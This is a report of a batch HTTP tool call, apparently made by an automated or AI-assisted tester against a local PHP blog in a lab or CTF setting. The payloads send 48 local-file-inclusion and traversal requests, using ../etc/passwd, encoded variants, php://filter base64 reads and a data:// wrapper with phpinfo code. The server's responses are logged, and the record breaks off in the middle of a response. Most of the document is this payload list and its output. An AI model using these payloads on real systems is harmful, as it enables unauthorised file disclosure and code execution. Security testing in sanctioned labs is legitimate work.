# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: batch_lfi_payloads_all_slugs
- **Call ID**: 3KZpoSEBSZZVYp8L3JFvQOYXP0J

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 10
delay-seconds: 0
https: auto
max-body-size: 512
method: GET
packet: |
    GET {{PATH}} HTTP/1.1
    Host: 127.0.0.1:32811
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    Accept: */*
paths: |-
    /post.php?id=../etc/passwd
    /post.php?id=php://filter/convert.base64-encode/resource=post
    /post.php?id=..%2f..%2fetc%2fpasswd
    /post.php?id=%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=The-Importance-of-Cybersecurity&../etc/passwd
    /post.php?id=The-Importance-of-Cybersecurity&php://filter/convert.base64-encode/resource=post
    /post.php?id=The-Importance-of-Cybersecurity&..%2f..%2fetc%2fpasswd
    /post.php?id=The-Importance-of-Cybersecurity&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=The-Importance-of-Cybersecurity&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=The-Importance-of-Cybersecurity&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=Introduction-to-Machine-Learning&../etc/passwd
    /post.php?id=Introduction-to-Machine-Learning&php://filter/convert.base64-encode/resource=post
    /post.php?id=Introduction-to-Machine-Learning&..%2f..%2fetc%2fpasswd
    /post.php?id=Introduction-to-Machine-Learning&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=Introduction-to-Machine-Learning&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=Introduction-to-Machine-Learning&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=Blockchain-Technology&../etc/passwd
    /post.php?id=Blockchain-Technology&php://filter/convert.base64-encode/resource=post
    /post.php?id=Blockchain-Technology&..%2f..%2fetc%2fpasswd
    /post.php?id=Blockchain-Technology&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=Blockchain-Technology&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=Blockchain-Technology&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=Advances-in-Renewable-Energy&../etc/passwd
    /post.php?id=Advances-in-Renewable-Energy&php://filter/convert.base64-encode/resource=post
    /post.php?id=Advances-in-Renewable-Energy&..%2f..%2fetc%2fpasswd
    /post.php?id=Advances-in-Renewable-Energy&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=Advances-in-Renewable-Energy&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=Advances-in-Renewable-Energy&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=Future-of-AI&../etc/passwd
    /post.php?id=Future-of-AI&php://filter/convert.base64-encode/resource=post
    /post.php?id=Future-of-AI&..%2f..%2fetc%2fpasswd
    /post.php?id=Future-of-AI&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=Future-of-AI&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=Future-of-AI&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=ScriptKiddie-v2&../etc/passwd
    /post.php?id=ScriptKiddie-v2&php://filter/convert.base64-encode/resource=post
    /post.php?id=ScriptKiddie-v2&..%2f..%2fetc%2fpasswd
    /post.php?id=ScriptKiddie-v2&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=ScriptKiddie-v2&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=ScriptKiddie-v2&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
    /post.php?id=EternalBlue&../etc/passwd
    /post.php?id=EternalBlue&php://filter/convert.base64-encode/resource=post
    /post.php?id=EternalBlue&..%2f..%2fetc%2fpasswd
    /post.php?id=EternalBlue&%2e%2e%2f%2e%2e%2fetc%2fpasswd
    /post.php?id=EternalBlue&php://filter/read=convert.base64-encode/resource=/etc/passwd
    /post.php?id=EternalBlue&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
redirect-times: 0
regexp-match: Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 48
[info] Concurrency: 10, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [2/48] /post.php?id=php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 22 bytes
[info] [1/48] /post.php?id=../etc/passwd -> Status: 200, Size: 37 bytes
[info] [10/48] /post.php?id=The-Importance-of-Cybersecurity&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 7986 bytes
[info] [4/48] /post.php?id=%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 37 bytes
[info] [7/48] /post.php?id=The-Importance-of-Cybersecurity&../etc/passwd -> Status: 200, Size: 7986 bytes
[info] [3/48] /post.php?id=..%2f..%2fetc%2fpasswd -> Status: 200, Size: 37 bytes
[info] [5/48] /post.php?id=php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 22 bytes
[info] [6/48] /post.php?id=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 22 bytes
[info] [8/48] /post.php?id=The-Importance-of-Cybersecurity&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 7986 bytes
[info] [9/48] /post.php?id=The-Importance-of-Cybersecurity&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 7986 bytes
[info] [11/48] /post.php?id=The-Importance-of-Cybersecurity&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 7986 bytes
[info] [12/48] /post.php?id=The-Importance-of-Cybersecurity&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 7986 bytes
[info] [14/48] /post.php?id=Introduction-to-Machine-Learning&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 7874 bytes
[info] [13/48] /post.php?id=Introduction-to-Machine-Learning&../etc/passwd -> Status: 200, Size: 7874 bytes
[info] [15/48] /post.php?id=Introduction-to-Machine-Learning&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 7874 bytes
[info] [16/48] /post.php?id=Introduction-to-Machine-Learning&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 7874 bytes
[info] [17/48] /post.php?id=Introduction-to-Machine-Learning&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 7874 bytes
[info] [18/48] /post.php?id=Introduction-to-Machine-Learning&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 7874 bytes
[info] [19/48] /post.php?id=Blockchain-Technology&../etc/passwd -> Status: 200, Size: 7721 bytes
[info] [20/48] /post.php?id=Blockchain-Technology&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 7721 bytes
[info] [21/48] /post.php?id=Blockchain-Technology&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 7721 bytes
[info] [22/48] /post.php?id=Blockchain-Technology&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 7721 bytes
[info] [23/48] /post.php?id=Blockchain-Technology&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 7721 bytes
[info] [24/48] /post.php?id=Blockchain-Technology&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 7721 bytes
[info] [32/48] /post.php?id=Future-of-AI&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 7554 bytes
[info] [25/48] /post.php?id=Advances-in-Renewable-Energy&../etc/passwd -> Status: 200, Size: 7987 bytes
[info] [26/48] /post.php?id=Advances-in-Renewable-Energy&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 7987 bytes
[info] [27/48] /post.php?id=Advances-in-Renewable-Energy&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 7987 bytes
[info] [28/48] /post.php?id=Advances-in-Renewable-Energy&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 7987 bytes
[info] [29/48] /post.php?id=Advances-in-Renewable-Energy&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 7987 bytes
[info] [30/48] /post.php?id=Advances-in-Renewable-Energy&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 7987 bytes
[info] [33/48] /post.php?id=Future-of-AI&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 7554 bytes
[info] [31/48] /post.php?id=Future-of-AI&../etc/passwd -> Status: 200, Size: 7554 bytes
[info] [34/48] /post.php?id=Future-of-AI&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 7554 bytes
[info] [35/48] /post.php?id=Future-of-AI&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 7554 bytes
[info] [36/48] /post.php?id=Future-of-AI&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 7554 bytes
[info] [37/48] /post.php?id=ScriptKiddie-v2&../etc/passwd -> Status: 200, Size: 8652 bytes
[info] [38/48] /post.php?id=ScriptKiddie-v2&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 8652 bytes
[info] [39/48] /post.php?id=ScriptKiddie-v2&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 8652 bytes
[info] [40/48] /post.php?id=ScriptKiddie-v2&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 8652 bytes
[info] [41/48] /post.php?id=ScriptKiddie-v2&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 8652 bytes
[info] [42/48] /post.php?id=ScriptKiddie-v2&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 8652 bytes
[info] [43/48] /post.php?id=EternalBlue&../etc/passwd -> Status: 200, Size: 7600 bytes
[info] [44/48] /post.php?id=EternalBlue&php://filter/convert.base64-encode/resource=post -> Status: 200, Size: 7600 bytes
[info] [45/48] /post.php?id=EternalBlue&..%2f..%2fetc%2fpasswd -> Status: 200, Size: 7600 bytes
[info] [46/48] /post.php?id=EternalBlue&%2e%2e%2f%2e%2e%2fetc%2fpasswd -> Status: 200, Size: 7600 bytes
[info] [47/48] /post.php?id=EternalBlue&php://filter/read=convert.base64-encode/resource=/etc/passwd -> Status: 200, Size: 7600 bytes
[info] [48/48] /post.php?id=EternalBlue&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B -> Status: 200, Size: 7600 bytes
[info] === Batch Request Summary ===
[info] Total: 48, Success: 48, Filtered: 0, Errors: 0
[info] Request #2: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #1: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #4: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #3: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #5: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #6: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #37: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #38: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #39: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #40: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #41: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Request #42: Found regexp 'Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1107478664.txt
[info] === Batch HTTP Request Results ===
Total Requests: 48
Successful: 48
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /post.php?id=php://filter/convert.base64-encode/resource=post
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #1 ---
Path: /post.php?id=../etc/passwd
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 37
   7 | 
   8 > Directory traversal attempt detected!
        ^~~~~~~~~~~~~~~~~~~~                


--- Request #7 ---
Path: /post.php?id=The-Importance-of-Cybersecurity&../etc/passwd
Status: 200
Size: 7986 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | The Importance of Cybersecurity</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #10 ---
Path: /post.php?id=The-Importance-of-Cybersecurity&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 7986 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | The Importance of Cybersecurity</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #4 ---
Path: /post.php?id=%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 37
   7 | 
   8 > Directory traversal attempt detected!
        ^~~~~~~~~~~~~~~~~~~~                


--- Request #3 ---
Path: /post.php?id=..%2f..%2fetc%2fpasswd
Status: 200
Size: 37 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 37

Directory traversal attempt detected!

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 37
   7 | 
   8 > Directory traversal attempt detected!
        ^~~~~~~~~~~~~~~~~~~~                


--- Request #5 ---
Path: /post.php?id=php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #6 ---
Path: /post.php?id=data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

Regexp Match [Directory traversal|not found|root:|PD9|phpinfo|Fatal|Warning|Notice]:
   5 | Content-Type: text/html; charset=UTF-8
   6 | Content-Length: 22
   7 | 
   8 > <p>Post not found.</p>
                ^~~~~~~~~~   


--- Request #8 ---
Path: /post.php?id=The-Importance-of-Cybersecurity&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 7986 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | The Importance of Cybersecurity</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #9 ---
Path: /post.php?id=The-Importance-of-Cybersecurity&..%2f..%2fetc%2fpasswd
Status: 200
Size: 7986 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | The Importance of Cybersecurity</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #11 ---
Path: /post.php?id=The-Importance-of-Cybersecurity&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 7986 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | The Importance of Cybersecurity</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #12 ---
Path: /post.php?id=The-Importance-of-Cybersecurity&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 7986 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7986


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | The Importance of Cybersecurity</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #14 ---
Path: /post.php?id=Introduction-to-Machine-Learning&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 7874 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7874


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Introduction to Machine Learning</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navb
... (truncated)

--- Request #13 ---
Path: /post.php?id=Introduction-to-Machine-Learning&../etc/passwd
Status: 200
Size: 7874 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7874


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Introduction to Machine Learning</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navb
... (truncated)

--- Request #15 ---
Path: /post.php?id=Introduction-to-Machine-Learning&..%2f..%2fetc%2fpasswd
Status: 200
Size: 7874 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7874


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Introduction to Machine Learning</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navb
... (truncated)

--- Request #16 ---
Path: /post.php?id=Introduction-to-Machine-Learning&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 7874 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7874


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Introduction to Machine Learning</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navb
... (truncated)

--- Request #17 ---
Path: /post.php?id=Introduction-to-Machine-Learning&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 7874 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7874


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Introduction to Machine Learning</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navb
... (truncated)

--- Request #18 ---
Path: /post.php?id=Introduction-to-Machine-Learning&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 7874 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7874


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Introduction to Machine Learning</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navb
... (truncated)

--- Request #19 ---
Path: /post.php?id=Blockchain-Technology&../etc/passwd
Status: 200
Size: 7721 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7721


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Blockchain Technology Explained</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #20 ---
Path: /post.php?id=Blockchain-Technology&php://filter/convert.base64-encode/resource=post
Status: 200
Size: 7721 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7721


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Blockchain Technology Explained</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #21 ---
Path: /post.php?id=Blockchain-Technology&..%2f..%2fetc%2fpasswd
Status: 200
Size: 7721 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7721


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Blockchain Technology Explained</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #22 ---
Path: /post.php?id=Blockchain-Technology&%2e%2e%2f%2e%2e%2fetc%2fpasswd
Status: 200
Size: 7721 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7721


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Blockchain Technology Explained</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #23 ---
Path: /post.php?id=Blockchain-Technology&php://filter/read=convert.base64-encode/resource=/etc/passwd
Status: 200
Size: 7721 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7721


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Blockchain Technology Explained</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navba
... (truncated)

--- Request #24 ---
Path: /post.php?id=Blockchain-Technology&data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8%2B
Status: 200
Size: 7721 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:18:38 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7721


<!DOCTYPE html>
